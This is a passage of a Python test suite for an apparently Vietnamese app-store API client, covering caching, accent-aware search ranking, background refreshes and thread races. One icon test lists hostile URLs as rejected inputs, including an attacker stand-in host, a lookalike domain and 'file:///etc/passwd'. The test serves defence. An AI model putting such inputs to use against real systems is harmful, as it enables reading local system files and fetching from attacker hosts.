            self.assertEqual(7, api.search("").total)
        with unittest.mock.patch.object(apps_api, "INDEX_MAX_BYTES", 100):
            api = apps_api.AppsApi(apps_api.ApiCache(self.dir / "small"), lang="vi", opener=FakeOpener(
                {INDEX: OFFICE, "/api/apps": fixture("search-krita.json")}), version="1")
            self.addCleanup(api.pool.shutdown, wait=True)
            self.assertEqual(2, api.search("krita").total)   # too large: the API answered

    def test_a_bad_list_in_the_cache_is_downloaded_again(self):
        self.cache.put(apps_api.INDEX_URL, b"not json")
        api = self.api({INDEX: OFFICE}, index=True)
        self.assertEqual(7, api.search("").total)
        self.assertEqual(1, len(self.opener.requests))


class IndexStaleTests(Base):
    """The list on disk is used at once for up to 7 days; after an hour it is downloaded again in the background."""

    def setUp(self):
        super().setUp()
        self.cache.put(apps_api.INDEX_URL, json.dumps(OFFICE).encode())
        # These tests count the list's downloads: no search of theirs also asks the API (TopUpTests do).
        patcher = unittest.mock.patch.object(apps_api, "TOP_UP_BELOW", 0)
        patcher.start()
        self.addCleanup(patcher.stop)

    def gated(self, answer):
        """An api whose opener waits for `release` before answering `answer`."""

        self.release = threading.Event()
        api = self.api({}, index=True)
        outer = self

        def opener(request, timeout=None):
            outer.opener.requests.append(request)
            outer.release.wait(10)
            return FakeResponse(json.dumps(answer).encode())

        api.opener = opener
        return api

    def test_a_list_younger_than_an_hour_is_not_downloaded(self):
        self.clock.now += 3000
        api = self.api({}, index=True)
        self.assertEqual(7, api.search("").total)
        api.pool.shutdown(wait=True)
        self.assertEqual([], self.opener.requests)

    def test_an_older_list_answers_at_once_and_the_callers_get_what_changed(self):
        self.clock.now += 2 * 3600
        newer = copy.deepcopy(OFFICE)
        newer["apps"][1]["short_desc"] = "Ứng dụng mới"
        api = self.gated(newer)
        got = {"categories": [], "search": [], "other": []}
        cats = api.categories(on_newer=got["categories"].append)
        page = api.search("văn phòng", on_newer=got["search"].append)
        api.search("calc", on_newer=got["other"].append)
        self.assertEqual("Ứng dụng", page.apps[0].short_desc)   # at once, from the list on disk
        self.release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(1, len(self.opener.requests))   # one download for the three callers
        self.assertEqual([], got["categories"])          # the categories did not change
        self.assertEqual([], got["other"])               # neither did this search
        self.assertEqual(["Ứng dụng mới"], [p.apps[0].short_desc for p in got["search"]])
        self.assertEqual("Ứng dụng mới", api.search("văn phòng").apps[0].short_desc)
        self.assertEqual(cats, api.categories())

    def test_the_same_list_only_renews_its_age(self):
        self.clock.now += 2 * 3600
        api = self.gated(OFFICE)
        got, parsed = [], []
        api.search("calc", on_newer=got.append)
        parse = api._parse_index
        api._parse_index = lambda raw: (parsed.append(raw), parse(raw))[1]
        self.release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(([], []), (got, parsed))   # not parsed again
        self.assertLess(self.cache.age(apps_api.INDEX_URL), 1)

    def test_a_refresh_replaces_the_list_in_memory_before_the_file(self):
        self.clock.now += 2 * 3600
        newer = copy.deepcopy(OFFICE)
        newer["apps"][0]["name"] = "Calc mới"
        api = self.api({INDEX: newer}, index=True)
        seen = []
        put = self.cache.put

        def spy(key, data):
            if key == apps_api.INDEX_URL:
                seen.append(api._index.search("calc mới").total)   # a caller that sees the new file sees the new list
            put(key, data)

        api.cache.put = spy
        api.search("")
        api.pool.shutdown(wait=True)
        self.assertEqual([1], seen)

    def test_a_list_older_than_7_days_is_downloaded_again(self):
        self.clock.now += 8 * 86400
        newer = index_doc(site_app("only", "Only"))
        api = self.api({INDEX: newer}, index=True)
        self.assertEqual(["only"], [a.slug for a in api.search("").apps])
        self.assertEqual(1, len(self.opener.requests))

    def test_first_callers_side_by_side_download_once(self):
        self.cache = apps_api.ApiCache(self.dir / "empty", clock=self.clock)
        api = self.gated(OFFICE)
        calls = [api.pool.submit(call) for call in (api.categories, api.featured_only, api.home_picks)]
        self.release.set()
        self.assertEqual([1, 0, 1], [len(call.result(10)) for call in calls])
        self.assertEqual(1, len(self.opener.requests))


def ranked(*apps):
    """A SiteIndex of apps (tuples: slug, name, short_desc and short_desc_en if any), searched in Vietnamese."""

    return apps_api.SiteIndex.parse(index_doc(*(site_app(*app[:3], **({"short_desc_en": app[3]} if len(app) > 3 else {}))
                                                for app in apps)), "vi")


class RankingTests(unittest.TestCase):
    """Accents typed order the matches: words with those accents first, words written without accents last. A word
    inside an English name counts as in the name; a Vietnamese word inside one comes last."""

    def slugs(self, index, query):
        return [app.slug for app in index.search(query).apps]

    def test_nhan_lists_the_messaging_apps_first(self):
        index = ranked(("enhancer", "REAL Video Enhancer", "Tăng chất lượng video"),
                       ("alien-arena", "Alien Arena", "Bắn súng nhanh"),
                       ("telegram", "Telegram", "Nhắn tin nhanh, nhóm và kênh lớn"),
                       ("signal", "Signal", "Nhắn tin bảo mật"))
        # "nhanh" is written without accents: last.
        self.assertEqual(["signal", "telegram", "alien-arena"], self.slugs(index, "nhắn"))
        # Without accents: whole words first. A word of 4 letters is not looked for inside a name (owner check 13/12),
        # so "Enhancer" is not listed.
        self.assertEqual(["signal", "telegram", "alien-arena"], self.slugs(index, "nhan"))

    def test_tien_and_lien_do_not_match_inside_english_names(self):
        index = ranked(("kpatience", "KPatience", "Trò chơi bài"), ("mmex", "MMEX", "Quản lý tiền"),
                       ("apps", "Apps", "Tiện ích nhỏ"), ("nextcloud", "Nextcloud Client", "Đồng bộ tệp"),
                       ("contacts", "Contacts", "Danh bạ, liên lạc"))
        self.assertEqual(["mmex", "apps"], self.slugs(index, "tiền"))   # "tiền" first, then "tiện", against A to Z
        self.assertEqual(["contacts"], self.slugs(index, "liên"))
        # 4 letters: not inside a word ("KPatience"), owner check 13/12.
        self.assertEqual(["apps", "mmex"], self.slugs(index, "tien"))
        self.assertEqual(["contacts"], self.slugs(index, "lien"))   # not inside "Client"

    def test_words_written_with_the_accents_typed_come_first_and_the_others_last(self):
        index = ranked(("cockpit", "Cockpit Client", "Quản lý máy chủ"), ("coc", "Coc", "Trò chơi"),
                       ("coccoc", "Cốc Cốc", "Trình duyệt"))
        # Against the tiers and A to Z: "Coc" is the whole name, but written without accents.
        self.assertEqual(["coccoc", "coc", "cockpit"], self.slugs(index, "cốc"))
        self.assertEqual(["coccoc", "coc", "cockpit"], self.slugs(index, "cốc cốc"))
        self.assertEqual(["coc", "coccoc", "cockpit"], self.slugs(index, "coc"))

    def test_what_telex_shows_while_an_english_name_is_typed_still_finds_it(self):
        index = ranked(("zoom", "Zoom", "Họp trực tuyến"), ("firefox", "Firefox", "Trình duyệt web"),
                       ("phan-mem", "Phần mềm", "Cài phần mềm"))
        self.assertEqual(["zoom"], self.slugs(index, "zô"))      # z-o-o
        self.assertEqual(["firefox"], self.slugs(index, "fỉ"))   # f-i-r

    def test_an_english_word_inside_a_name_counts_as_in_the_name(self):
        index = ranked(("fragments", "Fragments", "Tải torrent"), ("ktorrent", "KTorrent", "Trình tải"),
                       ("qbittorrent", "qBittorrent", "Tải tệp"), ("enhancer", "Enhancer", "Tăng chất lượng nhanh"),
                       ("telegram", "Telegram", "Nhắn tin"), ("rustdesk", "RustDesk", "Remote desktop"),
                       ("notes", "Notes", "Ghi chú trên desktop"))
        self.assertEqual(["ktorrent", "qbittorrent", "fragments"], self.slugs(index, "torrent"))
        self.assertEqual(["rustdesk", "notes"], self.slugs(index, "desk"))   # "desktop" in both, "desk" in one name
        # A Vietnamese word inside "Enhancer" does not count as in its name: "nhanh" matches, "nhắn" whole first.
        self.assertEqual(["telegram", "enhancer"], self.slugs(index, "nhan"))

    def test_a_short_query_is_not_found_inside_a_word(self):
        # Owner check 13/12: "word" listed 1Password. 4 letters or fewer: the start of a word only, the parts of a name
        # written in one (WeChat, 1Password, RustDesk) counting as words.
        index = ranked(("1password", "1Password", "Trình quản lý mật khẩu"),
                       ("wordgrinder", "WordGrinder", "Soạn thảo văn bản"), ("rustdesk", "RustDesk", "Điều khiển từ xa"),
                       ("wechat", "WeChat", "Nhắn tin"), ("qbittorrent", "qBittorrent", "Tải tệp"))
        self.assertEqual(["wordgrinder"], self.slugs(index, "word"))
        self.assertEqual(["1password"], self.slugs(index, "pass"))
        self.assertEqual(["1password"], self.slugs(index, "password"))
        self.assertEqual(["rustdesk"], self.slugs(index, "desk"))
        self.assertEqual(["wechat"], self.slugs(index, "chat"))
        self.assertEqual(["qbittorrent"], self.slugs(index, "torrent"))
        self.assertEqual([], self.slugs(index, "rent"))

    def test_the_accents_typed_order_the_whole_words_then_other_accents_then_none(self):
        # Against A to Z: "Nhắn" as typed, then "Nhận" (other accents), then "nhanh" (written without accents).
        index = ranked(("aa", "Aa", "Chạy nhanh"), ("mm", "Mm", "Nhận tin"), ("zz", "Zz", "Nhắn tin"))
        self.assertEqual(["zz", "mm", "aa"], self.slugs(index, "nhắn"))

    def test_a_whole_word_beats_one_that_only_starts_with_the_query(self):
        # Both names start with "scan"; Scanner's description has the word itself.
        index = ranked(("scanline", "Scanline", "Quét ảnh"), ("scanner", "Scanner", "Scan tài liệu"))
        self.assertEqual(["scanner", "scanline"], self.slugs(index, "scan"))

    def test_an_english_word_the_list_writes_with_accents_now_and_then_is_still_english(self):
        # "chat" twice, "chất" once: "chat" is not a Vietnamese word, so "chat" in "WeChat" is in its name.
        index = ranked(("element", "Element", "Chat an toàn"), ("aa", "Aa", "Tăng chất lượng"),
                       ("wechat", "WeChat", "Trò chuyện, gọi video", "Chat and calls"))
        self.assertEqual(["wechat", "aa", "element"], self.slugs(index, "chat"))

    def test_the_name_still_comes_first(self):
        index = ranked(("notes", "Notes", "Ghi chú, văn phòng"), ("van-phong", "Văn phòng", "Ứng dụng"),
                       ("vp-so", "Văn phòng số", "Số hoá"))
        self.assertEqual(["van-phong", "vp-so", "notes"], self.slugs(index, "văn phòng"))
        self.assertEqual(["van-phong", "vp-so", "notes"], self.slugs(index, "van phong"))

    def test_a_query_of_signs_finds_nothing_and_cpp_stays_a_word(self):
        index = ranked(("calculator", "Calculator", "Máy tính"), ("clion", "CLion", "IDE cho C và C++"),
                       ("monodevelop", "MonoDevelop", "IDE cho C#"))
        for query in ("#", "...", "🎮"):
            self.assertEqual(0, index.search(query).total, query)
        self.assertEqual(["clion"], self.slugs(index, "c++"))
        self.assertEqual(["monodevelop"], self.slugs(index, "c#"))
        self.assertEqual(3, index.search(" ").total)   # spaces only: no query

    def test_picks_keep_their_places_when_an_app_is_added(self):
        apps = [site_app(f"app-{n}", f"App {n}", icon_url=f"https://dl.flathub.org/{n}.png") for n in range(40)]
        before = apps_api.SiteIndex.parse(index_doc(*apps), "vi").picks("2026-12-08")
        new = site_app("new", "New", icon_url="https://dl.flathub.org/new.png")
        after = apps_api.SiteIndex.parse(index_doc(new, *apps), "vi").picks("2026-12-08")
        self.assertEqual(8, len(before))
        self.assertGreaterEqual(len({a.slug for a in before} & {a.slug for a in after}), 7)
        other_day = apps_api.SiteIndex.parse(index_doc(*apps), "vi").picks("2026-12-09")
        self.assertNotEqual([a.slug for a in before], [a.slug for a in other_day])


# What the site's API answers for a search: it reads the long descriptions too, and finds the query inside any word.
RUSTDESK = {"apps": [{"slug": "rustdesk", "name": "RustDesk", "short_desc": "Điều khiển máy từ xa",
                      "description": "Điều khiển máy tính từ xa, thay cho TeamViewer.", "is_verified": 1},
                     {"slug": "calc", "name": "Calc", "short_desc": "Bảng tính"},
                     {"slug": "qalculate", "name": "Qalculate!", "short_desc": "Máy tính khoa học",
                      "description": "Tính nhanh, dùng thay calc."},
                     {"slug": "phat-nhac", "name": "Phát nhạc", "short_desc": "Phát nhạc và podcast"},
                     {"slug": "karaoke", "name": "Karaoke", "short_desc": "Hát karaoke tại nhà"},
                     {"slug": "hat-studio", "name": "Hat Studio", "short_desc": "Phát video"}],
            "pagination": {"page": 1, "totalPages": 1, "total": 6}}


def apps_url(query, category=""):
    """The API's address for page 1 of a search, as AppsApi asks it."""

    params = {"limit": apps_api.PAGE_SIZE, "page": 1, "q": query, **({"category": category} if category else {}),
              "lang": "vi"}
    return apps_api.API_BASE + "/api/apps?" + urllib.parse.urlencode(params)


def named_after_the_query(request):
    """An API answer with one app named after the search's query."""

    query = urllib.parse.parse_qs(urllib.parse.urlsplit(request.full_url).query)["q"][0]
    return {"apps": [{"slug": query, "name": query.title(), "short_desc": "Mới"}]}


class TopUpTests(Base):
    """A search the list answers with fewer than TOP_UP_BELOW apps also gets the API's apps (long descriptions)."""

    def test_few_results_get_the_apis_apps_too(self):
        api = self.api({INDEX: OFFICE, "/api/apps": RUSTDESK}, index=True)
        got = []
        page = api.search("teamviewer", on_newer=got.append)
        self.assertEqual(0, page.total)   # at once, from the list: nothing there
        api.pool.shutdown(wait=True)
        self.assertEqual([["rustdesk"]], [[a.slug for a in p.apps] for p in got])   # the other apps lack the word
        asked = [r.full_url for r in self.opener.requests]
        self.assertEqual(apps_api.INDEX_URL, asked[0])
        self.assertIn("q=teamviewer", asked[1])

    def test_the_sites_apps_rank_with_the_lists_before_the_matches_without_the_accents_typed(self):
        # The list has "Kết ... an toàn" (both words with other accents) and "KeePassXC" ("ke" without accents); the
        # site finds "kế toán" in GnuCash's long description: GnuCash first, KeePassXC last.
        api = self.api({INDEX: index_doc(site_app("surfshark", "Surfshark", "Kết nối web an toàn"),
                                         site_app("keepassxc", "KeePassXC", "Quản lý mật khẩu an toàn")),
                        "/api/apps": {"apps": [{"slug": "gnucash", "name": "GnuCash", "short_desc": "Quản lý tài chính",
                                                "description": "Phần mềm kế toán cá nhân."}]}}, index=True)
        got = []
        self.assertEqual(["surfshark", "keepassxc"], [a.slug for a in api.search("kế toán", on_newer=got.append).apps])
        api.pool.shutdown(wait=True)
        self.assertEqual([["gnucash", "surfshark", "keepassxc"]], [[a.slug for a in p.apps] for p in got])

    def test_the_sites_apps_join_page_1_and_the_lists_later_pages_stay(self):
        coc = [site_app(f"coc-{n:02}", f"Coc {n:02}") for n in range(60)]   # written without accents: none close
        api = self.api({INDEX: index_doc(*coc), "/api/apps": {"apps": [
            {"slug": "coccoc", "name": "Cốc Cốc", "short_desc": "Trình duyệt"},
            {"slug": "coc-55", "name": "Coc 55", "description": "Pha cốc cà phê"}]}}, index=True)   # on page 2
        got = []
        api.search("cốc", on_newer=got.append)
        api.pool.shutdown(wait=True)
        (page,) = got
        self.assertEqual((1, 2, 61), (page.page, page.total_pages, page.total))
        self.assertEqual(["coccoc", "coc-00"], [a.slug for a in page.apps[:2]])
        self.assertEqual(51, len(page.apps))
        later = api.search("cốc", page=2)
        self.assertEqual([f"coc-{n}" for n in range(50, 60)], [a.slug for a in later.apps])

    def test_the_apis_answer_on_disk_joins_at_once(self):
        api = self.api({INDEX: OFFICE, "/api/apps": RUSTDESK}, index=True)
        api.search("calc", on_newer=lambda page: None)
        api.pool.shutdown(wait=True)
        api = self.api({INDEX: OFFICE, "/api/apps": RUSTDESK}, index=True)
        api._top_up_later = lambda job, seq: self.fail("a fresh answer on disk is not asked for again")
        got = []
        page = api.search("calc", on_newer=got.append)
        self.assertEqual(["calc", "qalculate"], [a.slug for a in page.apps])   # the list's own first
        api.pool.shutdown(wait=True)
        self.assertEqual([], got)
        self.assertEqual([], self.opener.requests)   # the list and the API's answer both come from the disk

    def test_enough_results_or_a_later_page_do_not_ask_the_api(self):
        api = self.api({INDEX: OFFICE, "/api/apps": RUSTDESK}, index=True)
        api.search("văn phòng", on_newer=lambda page: None)   # 5 apps in the list
        api.search("", "office", 1, on_newer=lambda page: None)   # no query
        api.search("#", on_newer=lambda page: None)   # no word
        api.search("teamviewer", page=2, on_newer=lambda page: None)
        api.pool.shutdown(wait=True)
        self.assertEqual([apps_api.INDEX_URL], [r.full_url for r in self.opener.requests])

    def test_matches_without_the_accents_typed_do_not_count_as_enough(self):
        api = self.api({INDEX: index_doc(*(site_app(f"coc-{n}", f"Coc {n}") for n in range(5))),
                        "/api/apps": RUSTDESK}, index=True)
        self.assertEqual(5, api.search("cốc", on_newer=lambda page: None).total)
        api.pool.shutdown(wait=True)
        self.assertEqual(apps_url("cốc"), self.opener.requests[-1].full_url)   # 5 "Coc", none "cốc": the API too

    def test_a_failing_api_leaves_the_lists_answer(self):
        api = self.api({INDEX: OFFICE, "/api/apps": urllib.error.URLError("no network")}, index=True)
        got = []
        self.assertEqual(["calc"], [a.slug for a in api.search("calc", on_newer=got.append).apps])
        api.pool.shutdown(wait=True)
        self.assertEqual([], got)

    def test_top_ups_run_one_at_a_time_and_only_the_newest_waits(self):
        api = self.api({INDEX: OFFICE}, index=True)
        api.categories()
        release, started = threading.Event(), threading.Event()
        outer = self

        def opener(request, timeout=None):
            outer.opener.requests.append(request)
            started.set()
            release.wait(10)
            return FakeResponse(json.dumps(named_after_the_query(request)).encode())

        api.opener = opener
        got = []
        for query in ("aaa", "bbb", "ccc"):
            api.search(query, on_newer=lambda page, query=query: got.append((query, [a.slug for a in page.apps])))
            started.wait(10)
        release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual([("aaa", ["aaa"]), ("ccc", ["ccc"])], got)   # "bbb" was replaced while "aaa" ran
        self.assertEqual(3, len(self.opener.requests))   # the list, then "aaa" and "ccc"

    def test_the_apis_apps_join_only_when_they_answer_the_query_with_its_accents(self):
        # The site finds "hát" inside "Phát nhạc" and "Phát video"; only an app with a word that starts with "hát"
        # joins, not "Hat Studio", whose "Hat" is written without the accents.
        api = self.api({INDEX: OFFICE, "/api/apps": RUSTDESK}, index=True)
        got = []
        api.search("hát", on_newer=got.append)
        api.pool.shutdown(wait=True)
        self.assertEqual([["karaoke"]], [[a.slug for a in p.apps] for p in got])
        # An answer that adds nothing calls nothing.
        api = self.api({INDEX: OFFICE, "/api/apps": RUSTDESK}, index=True)
        api.search("zzz", on_newer=got.append)
        api.pool.shutdown(wait=True)
        self.assertEqual(1, len(got))
        self.assertIn("q=zzz", self.opener.requests[-1].full_url)

    def test_an_older_answer_on_disk_shows_at_once_and_the_site_is_asked_one_search_at_a_time(self):
        api = self.api({INDEX: OFFICE}, index=True)
        api.categories()   # the list, downloaded now
        queries = ("teamv", "teamvi", "teamvie", "teamview")
        now = self.clock.now
        self.clock.now = now - 2 * 3600   # yesterday's typing left these answers
        for query in queries:
            self.cache.put(apps_url(query), json.dumps(RUSTDESK).encode())
        self.clock.now = now
        release, started = threading.Event(), threading.Event()
        lock, inflight, most = threading.Lock(), [0], [0]
        outer = self

        def opener(request, timeout=None):
            with lock:
                outer.opener.requests.append(request)
                inflight[0] += 1
                most[0] = max(most[0], inflight[0])
            started.set()
            release.wait(10)
            with lock:
                inflight[0] -= 1
            answer = copy.deepcopy(RUSTDESK)
            answer["apps"][0]["short_desc"] = "Mới"
            return FakeResponse(json.dumps(answer).encode())

        api.opener = opener
        api._refresh = lambda *args: self.fail("a search's answer is not refreshed outside the queue")
        got = []
        for query in queries:
            page = api.search(query, on_newer=lambda page, query=query: got.append((query, page.apps[0].short_desc)))
            self.assertEqual(["rustdesk"], [a.slug for a in page.apps])   # at once, from the disk
            self.assertTrue(started.wait(10))
        self.assertEqual(2, len(self.opener.requests))   # the list, then one search's answer
        release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(1, most[0])
        self.assertEqual([("teamv", "Mới"), ("teamview", "Mới")], got)   # the first one, then the newest

    def test_an_older_searchs_top_up_does_not_replace_a_newer_ones(self):
        api = self.api({})
        release, started = threading.Event(), threading.Event()
        ran = []

        def job(name):
            def run():
                ran.append(name)
                started.set()
                release.wait(10)
            return run

        api._top_up_later(job("first"), 1)
        self.assertTrue(started.wait(10))
        api._top_up_later(job("newest"), 3)
        api._top_up_later(job("older"), 2)   # its search began before the newest one: dropped
        release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(["first", "newest"], ran)

    def test_a_job_of_a_search_older_than_the_running_one_is_dropped(self):
        api = self.api({})
        release, started = threading.Event(), threading.Event()
        ran = []

        def job(name):
            def run():
                ran.append(name)
                started.set()
                release.wait(10)
            return run

        api._top_up_later(job("running"), 2)
        self.assertTrue(started.wait(10))
        api._top_up_later(job("older"), 1)   # nothing waits, but its search began before the running one's
        release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(["running"], ran)

    def test_a_query_in_a_category_and_its_top_up(self):
        doc = index_doc(site_app("calc", "Calc", "Bảng tính"),
                        site_app("calc-game", "Calc Game", "Trò chơi tính nhẩm", category_slug="games"))
        api = self.api({INDEX: doc, "/api/apps": {"apps": [
            {"slug": "qalculate", "name": "Qalculate!", "description": "Dùng thay calc.", "category_slug": "games"}]}},
            index=True)
        got = []
        self.assertEqual(["calc-game"], [a.slug for a in api.search("calc", "games", on_newer=got.append).apps])
        api.pool.shutdown(wait=True)
        self.assertEqual([["calc-game", "qalculate"]], [[a.slug for a in p.apps] for p in got])
        self.assertEqual(apps_url("calc", "games"), self.opener.requests[-1].full_url)

    def test_a_top_up_after_a_refresh_of_the_list_keeps_what_the_refresh_brought(self):
        self.cache.put(apps_api.INDEX_URL, json.dumps(OFFICE).encode())
        self.clock.now += 2 * 3600   # the list on disk is due for a refresh
        newer = copy.deepcopy(OFFICE)
        newer["apps"].append(site_app("zalo", "Zalo", "Nhắn tin", short_desc_en="Messenger"))
        api_started, refreshed = threading.Event(), threading.Event()
        got = []

        def on_newer(page):
            got.append([a.slug for a in page.apps])
            if "zalo" in got[-1]:
                refreshed.set()

        def opener(request, timeout=None):
            if urllib.parse.urlsplit(request.full_url).path == INDEX:
                api_started.wait(10)   # the top-up asks the site before the refresh of the list ends
                return FakeResponse(json.dumps(newer).encode())
            api_started.set()
            refreshed.wait(10)   # and the site answers after it
            return FakeResponse(json.dumps({"apps": [
                {"slug": "pidgin", "name": "Pidgin", "description": "Messenger cho nhiều mạng"}]}).encode())

        api = self.api({}, index=True)
        api.opener = opener
        self.assertEqual([], api.search("messenger", on_newer=on_newer).apps)
        api.pool.shutdown(wait=True)
        self.assertEqual([["zalo"], ["zalo", "pidgin"]], got)

    def test_a_refresh_that_ends_before_the_search_returns_still_gets_its_top_up(self):
        self.cache.put(apps_api.INDEX_URL, json.dumps(OFFICE).encode())
        self.clock.now += 2 * 3600   # the list on disk is due for a refresh
        newer = copy.deepcopy(OFFICE)
        newer["apps"].append(site_app("zalo", "Zalo", "Nhắn tin", short_desc_en="Messenger"))
        newer = apps_api.SiteIndex.parse(newer, "vi")
        api = self.api({"/api/apps": {"apps": [
            {"slug": "pidgin", "name": "Pidgin", "description": "Messenger cho nhiều mạng"}]}}, index=True)

        def refresh_at_once(listener, seen):   # its listener gets the newer list's page before search() returns
            with api._index_lock:
                api._index = newer
            listener(newer)

        api._refresh_index = refresh_at_once
        got = []
        self.assertEqual([], api.search("messenger", on_newer=lambda page: got.append([a.slug for a in page.apps])).apps)
        api.pool.shutdown(wait=True)
        self.assertEqual([["zalo"], ["zalo", "pidgin"]], got)


class IndexRaceTests(Base):
    """Downloads of the list shared between callers, and the guards that keep them few."""

    def test_an_offline_first_load_is_shared_by_the_callers_that_wait(self):
        api = self.api({}, index=True)
        release = threading.Event()
        outer = self

        def opener(request, timeout=None):
            outer.opener.requests.append(request)
            release.wait(10)
            raise urllib.error.URLError("no network")

        api.opener = opener
        calls = [api.pool.submit(call) for call in (api.categories, api.featured_only, api.home_picks)]
        threading.Timer(0.2, release.set).start()
        kinds = []
        for call in calls:
            with self.assertRaises(apps_api.ApiError) as ctx:
                call.result(10)
            kinds.append(ctx.exception.kind)
        self.assertEqual(["offline"] * 3, kinds)
        self.assertEqual(1, len(self.opener.requests))

    def test_a_cache_that_cannot_be_written_downloads_the_list_once_an_hour(self):
        api = self.api({INDEX: OFFICE}, index=True)
        api.cache.put = lambda key, data: None   # a full disk
        for query in ("calc", "văn", "writer", "", "phòng"):
            api.search(query)
        self.assertEqual(1, len(self.opener.requests))
        self.clock.now += apps_api.API_TTL - 1
        api.search("calc")
        self.clock.now += 2
        for query in ("calc", "văn", "writer"):
            api.search(query)
        api.pool.shutdown(wait=True)
        self.assertEqual(2, len(self.opener.requests))   # one more an hour later, in the same session

    def test_a_failing_refresh_keeps_the_list_and_waits_before_trying_again(self):
        self.cache.put(apps_api.INDEX_URL, json.dumps(OFFICE).encode())
        self.clock.now += 2 * 3600
        api = self.api({INDEX: urllib.error.HTTPError(apps_api.INDEX_URL, 500, "down", {}, None)}, index=True)
        got = []
        self.assertEqual(7, api.search("", on_newer=got.append).total)
        api.pool.shutdown(wait=True)
        self.assertEqual(([], 1), (got, len(self.opener.requests)))
        self.assertIsNone(api._index_listeners)
        api.pool = apps_api.ThreadPoolExecutor(max_workers=2)
        self.addCleanup(api.pool.shutdown, wait=True)
        api.search("")
        self.assertFalse(api._site_index()[1])   # not due within INDEX_RETRY
        self.assertIsNone(api._refresh_index(None, api._index))   # nor started by a caller that found it due before
        api.pool.shutdown(wait=True)
        api.pool = apps_api.ThreadPoolExecutor(max_workers=2)
        self.addCleanup(api.pool.shutdown, wait=True)
        self.assertEqual(1, len(self.opener.requests))   # within INDEX_RETRY: not asked again
        self.clock.now += apps_api.INDEX_RETRY + 1
        api.search("")
        api.pool.shutdown(wait=True)
        self.assertEqual(2, len(self.opener.requests))

    def test_a_caller_that_read_the_older_list_gets_the_newer_one(self):
        self.cache.put(apps_api.INDEX_URL, json.dumps(OFFICE).encode())
        self.clock.now += 2 * 3600
        newer = copy.deepcopy(OFFICE)
        newer["apps"][0]["name"] = "Calc mới"
        api = self.api({INDEX: newer}, index=True)
        old = api._site_index()[0]
        swapped = apps_api.SiteIndex.parse(newer, "vi")

        def derive(index):
            with api._index_lock:   # a refresh ends while this caller derives from the older list
                api._index = swapped
            return [app.name for app in index.search("").apps]

        self.assertIs(old, api._index)
        self.assertIn("Calc mới", api._indexed(derive, None, lambda: None))
        api.pool.shutdown(wait=True)
        self.assertEqual([], self.opener.requests)   # handed over, not downloaded again

    def test_an_older_refresh_does_not_clear_a_newer_refreshs_callers(self):
        self.cache.put(apps_api.INDEX_URL, json.dumps(OFFICE).encode())
        self.clock.now += 2 * 3600
        api = self.api({}, index=True)
        index = api._site_index()[0]
        release = threading.Event()

        def opener(request, timeout=None):
            release.wait(10)
            return FakeResponse(json.dumps(OFFICE).encode())

        api.opener = opener
        api._refresh_index(None, index)
        newer_callers = []
        with api._index_lock:
            api._index_listeners = newer_callers   # as if a newer refresh had started
        url = apps_api.API_BASE + "/api/categories"
        api._refresh(url, lambda answer: answer, b"", None)
        with api._refreshing_lock:
            api._refreshing[url] = newer_callers
        release.set()
        api.pool.shutdown(wait=True)
        self.assertIs(newer_callers, api._index_listeners)
        self.assertIs(newer_callers, api._refreshing[url])

    def test_try_again_asks_for_the_list_again_when_the_api_fails_too(self):
        down = urllib.error.HTTPError(apps_api.INDEX_URL, 500, "down", {}, None)
        api = self.api({INDEX: down, "/api/categories": down}, index=True)
        for _ in range(2):
            with self.assertRaises(apps_api.ApiError):
                api.categories()
        self.assertEqual(2, [r.full_url for r in self.opener.requests].count(apps_api.INDEX_URL))
        api = self.api({INDEX: down, "/api/categories": fixture("categories.json")}, index=True)
        api.categories()
        api.categories()   # the API answers: the list waits INDEX_RETRY
        self.assertEqual(1, [r.full_url for r in self.opener.requests].count(apps_api.INDEX_URL))


class IconTests(Base):
    def test_icon_hosts_allowlist(self):
        api = self.api({})
        for url in ("http://dl.flathub.org/a.png", "https://evil.example/a.png", "https://dl.flathub.org.evil.example/a.png",
                    "https://user@dl.flathub.org/a.png", "ftp://dl.flathub.org/a.png", "", "file:///etc/passwd"):
            self.assertIsNone(api.icon_file(url), url)
        self.assertEqual(self.opener.requests, [])

    def test_icon_is_fetched_once_and_kept(self):
        url = "https://apps-media.vietnamlinuxfamily.net/i/a.png"
        api = self.api({"/i/a.png": b"\x89PNG data"})
        path = api.icon_file(url)
        self.assertEqual(path.read_bytes(), b"\x89PNG data")
        self.assertEqual(api.icon_file(url), path)
        self.assertEqual(len(self.opener.requests), 1)
        self.clock.now += apps_api.ICON_TTL + 1
        api.icon_file(url)
        self.assertEqual(len(self.opener.requests), 2)

    def test_icon_too_big_or_failing_gives_none(self):
        api = self.api({"/big.png": b"x" * (1024 * 1024 + 1)})
        self.assertIsNone(api.icon_file("https://dl.flathub.org/big.png"))
        self.opener.error = urllib.error.URLError("down")
        self.assertIsNone(api.icon_file("https://dl.flathub.org/other.png"))


class MergeTests(Base):
    def site_discord(self):
        return self.api({"/api/apps": {"apps": [fixture("detail-discord.json"), fixture("search-krita.json")["apps"][0]]}}) \
            .search("discord").apps

    def test_merge_drops_site_duplicates_of_catalog(self):
        apps = self.site_discord()
        catalog_apps, site_apps = apps_api.merge_with_catalog(apps, CATALOG, "discord")
        self.assertEqual([a.id for a in catalog_apps], ["discord"])
        self.assertEqual([a.slug for a in site_apps], ["org.kde.krita"])

    def test_merge_drops_alias_duplicates(self):
        alias = next(a for a in CATALOG.apps.values() if a.flathub_alias)
        raw = copy.deepcopy(fixture("search-krita.json")["apps"][0])
        raw["flatpak_id"] = alias.flathub_alias
        site = self.api({"/api/apps": {"apps": [raw]}}).search("x").apps
        _, rest = apps_api.merge_with_catalog(site, CATALOG, "zzzz")
        self.assertEqual(rest, [])

    def site_app(self, slug, flatpak_id, app_center_id=None):
        raw = copy.deepcopy(fixture("search-krita.json")["apps"][0])
        raw["slug"], raw["flatpak_id"] = slug, flatpak_id
        if app_center_id is not None:
            raw["app_center_id"] = app_center_id
        # A query of its own: the API keeps the answers of a search.
        return self.api({"/api/apps": {"apps": [raw]}}).search(f"x {app_center_id or ''}").apps

    def test_a_site_app_without_a_flathub_id_is_the_catalog_app_of_its_slug(self):
        # The site's CHITUP Office is an AppImage: no Flathub id, and the catalog's id as its slug.
        site = self.site_app("chitup-office", "")
        self.assertEqual("chitup-office", CATALOG.app_for_site("", "chitup-office").id)
